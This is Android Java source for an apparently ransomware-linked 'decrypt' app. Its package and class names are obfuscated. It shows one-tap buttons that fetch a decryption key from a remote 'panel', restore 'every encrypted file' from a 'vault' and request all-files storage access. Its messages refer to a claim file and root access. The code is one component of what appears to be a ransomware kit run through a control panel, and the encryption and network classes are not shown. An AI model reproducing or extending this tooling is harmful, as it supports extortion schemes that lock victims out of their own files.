package com.parallax.decrypt.x8r;

import android.app.Activity;
import android.content.Intent;
import android.graphics.Color;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.provider.Settings;
import android.view.Gravity;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.TextView;

import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

/** One tap: fetch the key from the panel, then restore every encrypted file. */
public final class A1 extends Activity {
    private final ExecutorService worker = Executors.newSingleThreadExecutor();

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setGravity(Gravity.CENTER_HORIZONTAL);
        root.setPadding(28, 64, 28, 28);

        Button decrypt = new Button(this);
        decrypt.setText("DECRYPT ALL FILES");
        root.addView(decrypt);

        Button grant = new Button(this);
        grant.setText("GRANT ALL FILES ACCESS");
        root.addView(grant);

        TextView status = new TextView(this);
        status.setText("Key is fetched from the panel automatically.");
        status.setTextColor(Color.rgb(130, 215, 170));
        status.setTextSize(14);
        status.setPadding(0, 32, 0, 0);
        root.addView(status);

        decrypt.setOnClickListener(view -> {
            decrypt.setEnabled(false);
            status.setText("Fetching key…");
            worker.execute(() -> {
                String pem = E5.a(getApplicationContext());
                if (pem.isEmpty()) {
                    runOnUiThread(() -> {
                        status.setText("Panel key unavailable — check network, claim file, or root access.");
                        decrypt.setEnabled(true);
                    });
                    return;
                }
                status.post(() -> status.setText("Restoring…"));
                final int[] result = B2.a(pem);
                if (result[0] >= 0) E5.b();
                runOnUiThread(() -> {
                    if (result[0] < 0) {
                        status.setText("FAILED — wrong key, missing vault, or no file access.");
                    } else {
                        status.setText("Restored: " + result[0] + "   Failed: " + result[1]);
                    }
                    decrypt.setEnabled(true);
                });
            });
        });

        grant.setOnClickListener(view -> {
            try {
                if (Build.VERSION.SDK_INT >= 30 && !Environment.isExternalStorageManager()) {
                    Intent intent = new Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION);
                    intent.setData(Uri.parse("package:" + getPackageName()));
                    startActivity(intent);
                } else {
                    status.setText("Already has broad storage access (or root).");
                }
            } catch (Throwable ignored) {
                status.setText("Open the permission screen manually for this app.");
            }
        });

        setContentView(root);
    }

    @Override
    protected void onDestroy() {
        worker.shutdownNow();
        super.onDestroy();
    }
}
